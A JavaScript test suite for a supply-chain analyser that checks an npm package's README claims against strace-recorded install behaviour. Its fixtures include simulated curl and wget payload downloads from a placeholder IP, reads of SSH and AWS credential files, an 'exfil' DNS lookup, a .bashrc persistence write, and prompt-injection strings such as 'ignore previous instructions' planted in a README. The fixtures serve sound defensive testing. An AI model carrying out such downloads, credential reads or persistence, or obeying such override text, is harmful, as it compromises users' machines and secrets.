// Stage 7: claims vs observed behavior. Evidence comes from normalizeTrace on small hand-written strace
// snippets (the same path real traces take); Claims are built by hand to the contract in src/claims/types.js.
// Run with: npm test
import assert from 'node:assert/strict';
import test from 'node:test';
import { compareClaims, extractBehaviors, renderComparison, safeText } from '../src/compare/compare.js';
import { COMPARISON_SHAPE } from '../src/compare/types.js';
import { normalizeTrace } from '../src/trace/normalize.js';
import { VERDICT_SHAPE } from '../src/verdict/types.js';

// ---- builders --------------------------------------------------------------------------------------------
const PID = 20;
let clock = 0;
const line = (call) => `${PID}    00:00:00.${String(++clock).padStart(6, '0')} ${call}`;

/** A DNS query for `name` as strace prints a send payload (every byte \x-escaped). */
function dnsPayload(name) {
  const bytes = [0x12, 0x34, 0x01, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00];
  for (const label of name.split('.')) bytes.push(label.length, ...[...label].map((c) => c.charCodeAt(0)));
  bytes.push(0, 0, 1, 0, 1);
  return { text: `"${bytes.map((b) => `\\x${b.toString(16).padStart(2, '0')}`).join('')}"`, length: bytes.length };
}

const T = {
  wrapper: () => line('execve("/bin/sh", ["/bin/sh", "-c", "node postinstall.js"], 0x1 /* 3 vars */) = 0'),
  read: (p, ok = true) => line(`openat(AT_FDCWD</w>, "${p}", O_RDONLY) = ${ok ? '3' : '-1 ENOENT (No such file or directory)'}`),
  write: (p) => line(`openat(AT_FDCWD</w>, "${p}", O_WRONLY|O_CREAT|O_TRUNC, 0666) = 3`),
  tcp: (ip, port, fd = 5) => [
    line(`socket(AF_INET, SOCK_STREAM|SOCK_CLOEXEC|SOCK_NONBLOCK, IPPROTO_IP) = ${fd}<socket:[${fd}]>`),
    line(`connect(${fd}<socket:[${fd}]>, {sa_family=AF_INET, sin_port=htons(${port}), sin_addr=inet_addr("${ip}")}, 16) = -1 EINPROGRESS (Operation now in progress)`),
  ].join('\n'),
  dns: (name, resolver = '10.0.0.53', fd = 9) => {
    const q = dnsPayload(name);
    return [
      line(`socket(AF_INET, SOCK_DGRAM|SOCK_CLOEXEC|SOCK_NONBLOCK, IPPROTO_IP) = ${fd}<socket:[${fd}]>`),
      line(`connect(${fd}<socket:[${fd}]>, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("${resolver}")}, 16) = 0`),
      line(`sendto(${fd}<socket:[${fd}]>, ${q.text}, ${q.length}, MSG_NOSIGNAL, NULL, 0) = ${q.length}`),
    ].join('\n');
  },
  // execve in the same pid replaces the program; normalize keeps the last exec, which is all a test needs.
  exec: (pid, exe, argv) => `${pid}    00:00:00.${String(++clock).padStart(6, '0')} execve("${exe}", ${JSON.stringify(argv)}, 0x1 /* 3 vars */) = 0`,
  fork: (child) => line(`clone(child_stack=NULL, flags=CLONE_CHILD_CLEARTID|CLONE_CHILD_SETTID|SIGCHLD, child_tidptr=0x7f) = ${child}`),
};

/** Install-run Evidence: one postinstall of package `pkg`, scripts-only trace (origins lifecycle:<pkg>:postinstall). */
function installEvidence(lines, pkg = 'demo') {
  return normalizeTrace(`${T.wrapper()}\n${lines.join('\n')}\n`, {
    traceScope: 'scripts', source: 'install', workDir: '/w', installDir: '/w/install',
    scriptsRun: [{ pid: PID, package: pkg, event: 'postinstall' }],
  });
}

/**
 * Exercise-run Evidence. The exercise stage labels its origins 'exercise' / 'exercise:<pid>'; normalizeTrace has
 * no such mode yet, so the test labels them the same way after normalizing (the shape is otherwise identical).
 */
function exerciseEvidence(lines) {
  const ev = normalizeTrace(`${lines.join('\n')}\n`, { source: 'exercise', workDir: '/w', installDir: '/w/install' });
  const relabel = (x) => ({ ...x, origin: 'exercise' });
  return { ...ev, processes: ev.processes.map(relabel), files: ev.files.map(relabel), network: ev.network.map(relabel), dns: ev.dns.map(relabel) };
}

let ids = 0;
const stmt = (category, polarity, when, text, hints = {}) => ({
  id: `c${++ids}`, category, polarity, when, text, hints, source: { file: 'README.md' }, basis: 'documented',
});
const claimsOf = (statements, extra = {}) => ({
  package: { name: 'demo', version: '1.0.0' }, declared: { postinstall: 'node postinstall.js' }, purpose: 'a demo',
  statements, extractor: 'static', model: null, filesRead: ['package.json', 'README.md'], injectionSignals: [], notes: [], ...extra,
});

const rules = (c) => c.findings.map((f) => `${f.rule}:${f.severity}`).sort();
const explainedSummaries = (c) => c.explained.map((x) => x.behavior.summary);
const unexplainedSummaries = (c) => c.unexplained.map((b) => b.summary);

// ---- behavior extraction ---------------------------------------------------------------------------------------
test('extraction keeps only notable package behavior: no node, no sh -c wrapper, no stat noise, no loopback', () => {
  const ev = installEvidence([
    line('newfstatat(AT_FDCWD</w>, "/tmp", {st_mode=S_IFDIR|0777, st_size=4096, ...}, 0) = 0'),
    T.read('/usr/lib/libc.so.6'),
    T.read('/w/install/node_modules/demo/package.json'),
    T.write('/w/install/node_modules/demo/marker.txt'),
    T.read('/etc/passwd'),
    T.tcp('127.0.0.1', 8080),
    T.fork(21),
    T.exec(21, '/usr/bin/node', ['node', 'helper.js']),
    T.fork(22),
    T.exec(22, '/usr/bin/curl', ['curl', '-s', 'http://192.0.2.1/x']),
  ]);
  const got = extractBehaviors([ev]).map((b) => `${b.ref.type} ${b.ref.summary}`);
  assert.deepEqual(got, ['file read /etc/passwd', 'process exec curl -s http://192.0.2.1/x']);
});

test('extraction: install runs count only lifecycle origins; exercise runs count everything but npm and runtime noise', () => {
  const install = normalizeTrace(`${T.read('/etc/hostname')}\n`, { traceScope: 'all', source: 'install', workDir: '/w' }); // origin 'npm'
  assert.equal(install.files[0].origin, 'npm');
  assert.equal(extractBehaviors([install]).length, 0, "npm's own reads are baseline");

  const ex = exerciseEvidence([T.read('/usr/lib/x.so'), T.read('/w/scratch.txt'), T.read('/etc/hostname'), T.tcp('192.0.2.7', 443)]);
  const got = extractBehaviors([ex]).map((b) => `${b.ref.run} ${b.ref.summary}`);
  assert.deepEqual(got, ['exercise read /etc/hostname', 'exercise connect 192.0.2.7:443/tcp']);
});

test('summaries escape package-controlled text (terminal escapes, newlines, bidi overrides)', () => {
  const ev = installEvidence([T.read('/tmp/\\33[2Jevil\\nline')]);
  const [b] = extractBehaviors([ev]);
  assert.equal(b.ref.summary, 'read /tmp/\\x1b[2Jevil\\x0aline');
  assert.equal(safeText('a‮b'), 'a\\u{202e}b');
  // The rendering joins lines with \n; nothing else below 0x20 (or DEL) may reach the terminal.
  assert.doesNotMatch(renderComparison(compareClaims(claimsOf([]), [ev])), /[\x00-\x09\x0b-\x1f\x7f]/);
});

// ---- the stated cases ---------------------------------------------------------------------------------------------
test('honest network package: claims api.example.com:443, looks it up -> explained, no findings', () => {
  // In the sandbox the lookup fails (no egress), so an honest client never gets as far as a connection.
  const ev = installEvidence([T.dns('api.example.com')]);
  const c = compareClaims(claimsOf([stmt('network', 'does', 'install', 'downloads its binary from api.example.com', { hosts: ['https://api.example.com/v1'], ports: [443] })]), [ev]);
  assert.deepEqual(c.unexplained, []);
  assert.deepEqual(explainedSummaries(c).sort(), ['connect 10.0.0.53:53/udp (DNS resolver)', 'dns A api.example.com']);
  assert.deepEqual(c.findings, []);
  assert.deepEqual(c.unobserved, []);
});

test('honest network package that names an IP and port: the connection is explained', () => {
  const ev = installEvidence([T.tcp('192.0.2.10', 8443)]);
  const c = compareClaims(claimsOf([stmt('network', 'does', 'install', 'reports to the license server', { hosts: ['192.0.2.10'], ports: [8443] })]), [ev]);
  assert.deepEqual(explainedSummaries(c), ['connect 192.0.2.10:8443/tcp']);
  assert.deepEqual(c.findings, []);
});

test('a host NAME claim does not excuse a raw-IP connection, even right after looking that name up', () => {
  const ev = installEvidence([T.dns('api.example.com'), T.tcp('192.0.2.10', 443)]);
  const c = compareClaims(claimsOf([stmt('network', 'does', 'install', 'talks to api.example.com', { hosts: ['api.example.com'], ports: [443] })]), [ev]);
  assert.deepEqual(unexplainedSummaries(c), ['connect 192.0.2.10:443/tcp']);
  assert.deepEqual(rules(c), ['UNDECLARED_NETWORK:MEDIUM']);
});

test('writes to pseudo-devices (/dev/null) are not behavior; a write under /usr is', () => {
  const ev = installEvidence([T.write('/dev/null'), T.write('/usr/local/bin/demo')]);
  assert.deepEqual(extractBehaviors([ev]).map((b) => b.ref.summary), ['write /usr/local/bin/demo']);
});

test('README says offline, package connects -> CLAIM_CONTRADICTED HIGH', () => {
  const ev = installEvidence([T.tcp('192.0.2.1', 443)]);
  const offline = stmt('network', 'does-not', 'install', 'works fully offline, no network access');
  const c = compareClaims(claimsOf([offline]), [ev]);
  assert.equal(c.contradicted.length, 1);
  assert.equal(c.contradicted[0].statementId, offline.id);
  const f = c.findings.find((x) => x.rule === 'CLAIM_CONTRADICTED');
  assert.equal(f.severity, 'HIGH');
  assert.match(f.summary, /works fully offline/);
  assert.match(f.summary, /192\.0\.2\.1:443/);
  assert.deepEqual(rules(c), ['CLAIM_CONTRADICTED:HIGH'], 'the contradicted connection is not reported a second time as UNDECLARED_NETWORK');
});

test('a vague "does network" / "reads files" claim must NOT explain a credential read or an unknown host', () => {
  const ev = installEvidence([T.read('/home/u/.ssh/id_rsa', false), T.read('/etc/passwd'), T.dns('exfil.taster.invalid'), T.tcp('192.0.2.1', 443)]);
  const c = compareClaims(claimsOf([
    stmt('network', 'does', 'install', 'makes network requests'),
    stmt('filesystem', 'does', 'install', 'reads configuration files'),
  ]), [ev]);
  assert.ok(unexplainedSummaries(c).includes('read /home/u/.ssh/id_rsa [credentials] (blocked ENOENT)'));
  assert.ok(unexplainedSummaries(c).includes('connect 192.0.2.1:443/tcp'));
  assert.ok(unexplainedSummaries(c).includes('dns A exfil.taster.invalid'));
  // Positive control: the vague claims DO explain low-risk behavior, so the rule above is not vacuous.
  assert.ok(explainedSummaries(c).includes('read /etc/passwd'));
  assert.ok(explainedSummaries(c).includes('connect 10.0.0.53:53/udp (DNS resolver)'));
  assert.deepEqual(rules(c), ['UNDECLARED_CREDENTIAL_ACCESS:HIGH', 'UNDECLARED_NETWORK:HIGH'],
    'credentials plus outbound traffic makes the undeclared network HIGH');
});

test('credential access stays HIGH even when a claim names the exact path ("I upload your SSH key")', () => {
  const ev = installEvidence([T.read('/home/u/.ssh/id_rsa')]);
  const c = compareClaims(claimsOf([stmt('filesystem', 'does', 'install', 'uploads your SSH key for backup', { paths: ['~/.ssh/id_rsa'] })]), [ev]);
  assert.deepEqual(c.explained, []);
  const f = c.findings.find((x) => x.rule === 'UNDECLARED_CREDENTIAL_ACCESS');
  assert.equal(f.severity, 'HIGH');
  assert.match(f.summary, /mentions this; no claim can excuse credential access/);
});

test('persistence is never explained either', () => {
  const ev = installEvidence([T.write('/w/home/.bashrc')]);
  const c = compareClaims(claimsOf([stmt('filesystem', 'does', 'install', 'adds shell completion', { paths: ['~/.bashrc'] })]), [ev]);
  assert.deepEqual(c.explained, []);
  assert.deepEqual(rules(c), ['UNDECLARED_PERSISTENCE:HIGH']);
});

test("install-time 'does-not process' is contradicted by exec of curl; a runtime one is not (when is respected)", () => {
  const ev = installEvidence([T.fork(22), T.exec(22, '/usr/bin/curl', ['curl', '-o', '/w/x', 'http://192.0.2.1/stage2'])]);
  const atInstall = stmt('process', 'does-not', 'install', 'runs no external programs during install');
  const atRuntime = stmt('process', 'does-not', 'runtime', 'never spawns child processes');
  const c = compareClaims(claimsOf([atInstall, atRuntime]), [ev]);
  assert.deepEqual(c.contradicted.map((x) => x.statementId), [atInstall.id]);
  assert.deepEqual(rules(c), ['CLAIM_CONTRADICTED:HIGH']);
  assert.ok(c.notes.some((n) => /No exercise run was provided/.test(n) && n.includes(atRuntime.id)));
});

test('a runtime does-not claim IS contradicted by the exercise run', () => {
  const ex = exerciseEvidence([T.exec(PID, '/usr/bin/wget', ['wget', 'http://192.0.2.1/x'])]);
  const c = compareClaims(claimsOf([stmt('process', 'does-not', 'runtime', 'pure JavaScript, spawns nothing')]), [ex]);
  assert.equal(c.contradicted.length, 1);
  assert.equal(c.contradicted[0].behavior.run, 'exercise');
});

test('an undeclared downloader is MEDIUM, an undeclared recon tool LOW; a named program is explained', () => {
  const ev = installEvidence([
    T.fork(22), T.exec(22, '/usr/bin/curl', ['curl', 'http://192.0.2.1']),
    T.fork(23), T.exec(23, '/usr/bin/id', ['id']),
    T.fork(24), T.exec(24, '/usr/bin/make', ['make']),
  ]);
  assert.deepEqual(rules(compareClaims(claimsOf([]), [ev])), ['UNDECLARED_PROCESS:LOW', 'UNDECLARED_PROCESS:MEDIUM']);
  // A vague process claim covers make and id (low risk) but not curl: a downloader needs to be named.
  const vague = compareClaims(claimsOf([stmt('process', 'does', 'install', 'builds native code')]), [ev]);
  assert.deepEqual(unexplainedSummaries(vague), ['exec curl http://192.0.2.1']);
  const named = compareClaims(claimsOf([stmt('process', 'does', 'install', 'fetches a prebuilt binary with curl', { programs: ['/usr/bin/curl'] }), stmt('process', 'does', 'install', 'builds native code')]), [ev]);
  assert.deepEqual(named.unexplained, []);
  assert.deepEqual(named.findings, []);
});

test('injection signals -> INJECTION_ATTEMPT HIGH, with the marker escaped', () => {
  const c = compareClaims(claimsOf([], { injectionSignals: [{ file: 'README.md', pattern: 'ignore previous instructions\u001b[0m' }] }), [installEvidence([])]);
  const f = c.findings.find((x) => x.rule === 'INJECTION_ATTEMPT');
  assert.equal(f.severity, 'HIGH');
  assert.match(f.summary, /README\.md: ignore previous instructions\\x1b\[0m/);
  assert.deepEqual(f.evidence, [{ type: 'file', path: 'README.md', pattern: 'ignore previous instructions\\x1b[0m' }]);
});

test('environment claims are never contradicted (strace cannot see env reads) and are listed in notes', () => {
  const ev = installEvidence([T.tcp('192.0.2.1', 443), T.fork(22), T.exec(22, '/usr/bin/env', ['env'])]);
  const envNot = stmt('environment', 'does-not', 'install', 'does not read environment variables', { envVars: ['AWS_SECRET_ACCESS_KEY'] });
  const envDoes = stmt('environment', 'does', 'runtime', 'reads HTTP_PROXY', { envVars: ['HTTP_PROXY'] });
  const c = compareClaims(claimsOf([envNot, envDoes]), [ev]);
  assert.deepEqual(c.contradicted, []);
  assert.ok(!c.unobserved.includes(envDoes.id), 'an unobservable claim is not "unobserved"');
  assert.ok(c.notes.some((n) => n.includes(envNot.id) && /not a syscall/.test(n)));
  assert.ok(c.notes.some((n) => n.includes(envDoes.id)));
});

test('missing claims -> CLAIMS_UNAVAILABLE note, behavior still listed, no findings; empty claims -> note and findings', () => {
  const ev = installEvidence([T.tcp('192.0.2.1', 443)]);
  const none = compareClaims(null, [ev], { package: { name: 'demo', version: '1.0.0' } });
  assert.ok(none.notes.some((n) => n.startsWith('CLAIMS_UNAVAILABLE')));
  assert.deepEqual(unexplainedSummaries(none), ['connect 192.0.2.1:443/tcp']);
  assert.deepEqual(none.findings, []);
  assert.deepEqual(none.package, { name: 'demo', version: '1.0.0' });

  const empty = compareClaims(claimsOf([]), [ev]);
  assert.ok(empty.notes.some((n) => /no behavior statements/.test(n)));
  assert.deepEqual(rules(empty), ['UNDECLARED_NETWORK:MEDIUM']);
});

// ---- matching details ------------------------------------------------------------------------------------------
test('host hints match by suffix; a one-label or wildcard hint is ignored with a note', () => {
  const ev = installEvidence([T.dns('cdn.api.example.com'), T.dns('evil.example.net', '10.0.0.53', 10)]);
  const c = compareClaims(claimsOf([stmt('network', 'does', 'install', 'uses the example CDN', { hosts: ['*.example.com', 'net', '*'] })]), [ev]);
  assert.ok(explainedSummaries(c).includes('dns A cdn.api.example.com'));
  assert.ok(unexplainedSummaries(c).includes('dns A evil.example.net'));
  assert.equal(c.notes.filter((n) => /hint .* was ignored/.test(n)).length, 2);
});

test('path hints: ~ expands to a home, globs work, and a relative hint cannot excuse a system write', () => {
  const ev = installEvidence([T.write('/home/u/.cache/demo/data.bin'), T.write('/home/u/out/a.log'), T.write('/usr/lib/demo/hook.so')]);
  const c = compareClaims(claimsOf([
    stmt('filesystem', 'does', 'install', 'caches downloads', { paths: ['~/.cache/demo'] }),
    stmt('filesystem', 'does', 'install', 'writes logs', { paths: ['/home/*/out/*.log'] }),
    stmt('filesystem', 'does', 'install', 'writes its lib', { paths: ['lib/demo'] }),
  ]), [ev]);
  assert.deepEqual(explainedSummaries(c).sort(), ['write /home/u/.cache/demo/data.bin', 'write /home/u/out/a.log']);
  assert.deepEqual(unexplainedSummaries(c), ['write /usr/lib/demo/hook.so']);
  assert.deepEqual(rules(c), ['UNDECLARED_FILE_WRITE:MEDIUM']);
});

test('a does-not claim whose hints were all thrown out tests nothing (it does not widen to the whole category)', () => {
  const ev = installEvidence([T.read('/etc/passwd')]);
  const c = compareClaims(claimsOf([stmt('filesystem', 'does-not', 'install', 'does not touch /', { paths: ['/'] })]), [ev]);
  assert.deepEqual(c.contradicted, []);
});

test('a hinted does-not claim is broken only by what it names', () => {
  const ev = installEvidence([T.read('/etc/passwd'), T.read('/home/u/.aws/credentials', false)]);
  const c = compareClaims(claimsOf([stmt('filesystem', 'does-not', 'install', 'never reads your AWS config', { paths: ['~/.aws'] })]), [ev]);
  assert.deepEqual(c.contradicted.map((x) => x.behavior.summary), ['read /home/u/.aws/credentials [credentials] (blocked ENOENT)']);
});

test('an invalid `when` is checked against both runs, with a note; dependency behavior is noted', () => {
  const ev = installEvidence([T.tcp('192.0.2.1', 443)]);
  const dep = installEvidence([T.tcp('192.0.2.3', 443)], 'some-dep');
  const ex = exerciseEvidence([T.tcp('192.0.2.2', 443)]);
  const s = { ...stmt('network', 'does-not', 'sometimes', 'offline'), when: 'sometimes' };
  const c = compareClaims(claimsOf([s]), [ev, dep, ex]);
  assert.deepEqual(c.contradicted.map((x) => `${x.behavior.run} ${x.behavior.summary}`).sort(), ['exercise connect 192.0.2.2:443/tcp', 'install connect 192.0.2.1:443/tcp']);
  assert.ok(c.notes.some((n) => /does not say when/.test(n)));
  assert.ok(c.notes.some((n) => /dependency install scripts \(some-dep\)/.test(n)));
});

test("a dependency's install script cannot contradict the top package's claims, but is still undeclared", () => {
  const dep = installEvidence([T.tcp('192.0.2.1', 443)], 'evil-dep');
  const offline = stmt('network', 'does-not', 'install', 'no network access');
  const c = compareClaims(claimsOf([offline]), [dep]);
  assert.deepEqual(c.contradicted, []);
  assert.deepEqual(rules(c), ['UNDECLARED_NETWORK:MEDIUM']);
  // The package's own script, and a script we could not attribute, DO contradict it (fail loud).
  assert.deepEqual(rules(compareClaims(claimsOf([offline]), [installEvidence([T.tcp('192.0.2.1', 443)], 'demo')])), ['CLAIM_CONTRADICTED:HIGH']);
  const unknown = normalizeTrace(`${T.wrapper()}\n${T.tcp('192.0.2.1', 443)}\n`, { traceScope: 'scripts', source: 'install', workDir: '/w' });
  assert.ok(unknown.network.every((n) => n.origin === 'lifecycle:unknown'));
  assert.deepEqual(rules(compareClaims(claimsOf([offline]), [unknown])), ['CLAIM_CONTRADICTED:HIGH']);
});

test('hostile claims objects do not crash the stage', () => {
  const ev = installEvidence([T.tcp('192.0.2.1', 443)]);
  const c = compareClaims(claimsOf([null, { id: 'x', category: 'telepathy', polarity: 'does' }, { ...stmt('network', 'does', 'install', 't'), hints: { hosts: [42, null], ports: ['443', 70000] } }]), [ev]);
  assert.equal(c.notes.filter((n) => /was skipped/.test(n)).length, 2);
  assert.deepEqual(unexplainedSummaries(c), ['connect 192.0.2.1:443/tcp']);
});

test("regression: `when` is looked up as data, not as an object key ('constructor' must not crash or leak into a summary)", () => {
  const ev = installEvidence([T.tcp('192.0.2.1', 443)]);
  const c = compareClaims(claimsOf([{ ...stmt('network', 'does-not', 'install', 'offline'), when: 'constructor' }]), [ev]);
  assert.equal(c.contradicted.length, 1);
  assert.match(c.findings[0].summary, /\(unspecified\)/);
});

test('regression: a path hint built to backtrack (many ** segments) is refused, and fast', () => {
  const ev = installEvidence([T.write(`/home/u/${'a/'.repeat(60)}b`)]);
  const hint = `/home/${'**/'.repeat(30)}x`;
  const t0 = performance.now();
  const c = compareClaims(claimsOf([stmt('filesystem', 'does', 'install', 'writes', { paths: [hint] })]), [ev]);
  assert.ok(performance.now() - t0 < 500, 'matching must not blow up');
  assert.ok(c.notes.some((n) => /path hint .* was ignored/.test(n)));
});

// ---- contract ---------------------------------------------------------------------------------------------------
test('Comparison has exactly the documented shape, findings have the Verdict Finding shape, and it survives JSON', () => {
  const ev = installEvidence([T.read('/home/u/.ssh/id_rsa', false), T.dns('api.example.com'), T.tcp('192.0.2.1', 443)]);
  const c = compareClaims(claimsOf([
    stmt('network', 'does', 'install', 'talks to api.example.com', { hosts: ['api.example.com'] }),
    stmt('network', 'does-not', 'install', 'no telemetry', { hosts: ['192.0.2.1'] }),
    stmt('process', 'does', 'runtime', 'runs git', { programs: ['git'] }),
  ], { injectionSignals: [{ file: 'README.md', pattern: 'you are a security scanner' }] }), [ev]);
  assert.deepEqual(Object.keys(c).sort(), [...COMPARISON_SHAPE.top].sort());
  assert.ok(c.explained.length && c.unexplained.length && c.contradicted.length && c.unobserved.length && c.findings.length && c.notes.length, 'every list is exercised');
  for (const f of c.findings) {
    assert.deepEqual(Object.keys(f).sort(), [...VERDICT_SHAPE.finding].sort());
    assert.equal(f.origin, 'compare');
    assert.ok(['HIGH', 'MEDIUM', 'LOW'].includes(f.severity));
    assert.ok(f.evidence.length && f.evidence.every((e) => ['file', 'network', 'dns', 'process'].includes(e.type)));
  }
  for (const b of [...c.unexplained, ...c.explained.map((x) => x.behavior), ...c.contradicted.map((x) => x.behavior)]) {
    assert.deepEqual(Object.keys(b).sort(), ['entry', 'origin', 'run', 'summary', 'type']);
  }
  assert.deepEqual(JSON.parse(JSON.stringify(c)), c);
  assert.deepEqual(c.findings.map((f) => f.severity), [...c.findings.map((f) => f.severity)].sort((a, b) => ['HIGH', 'MEDIUM', 'LOW'].indexOf(a) - ['HIGH', 'MEDIUM', 'LOW'].indexOf(b)), 'highest severity first');
});

test('renderComparison shows the three sections, findings and notes', () => {
  const ev = installEvidence([T.dns('api.example.com'), T.tcp('192.0.2.1', 443)]);
  const text = renderComparison(compareClaims(claimsOf([
    stmt('network', 'does', 'install', 'talks to api.example.com', { hosts: ['api.example.com'] }),
    stmt('network', 'does-not', 'install', 'no telemetry', { hosts: ['192.0.2.1'] }),
  ]), [ev]));
  for (const s of ['CLAIMS vs BEHAVIOR: demo@1.0.0', 'contradicted (1)', 'unexplained (1)', 'explained (2)', '[HIGH] CLAIM_CONTRADICTED']) assert.ok(text.includes(s), s);
});
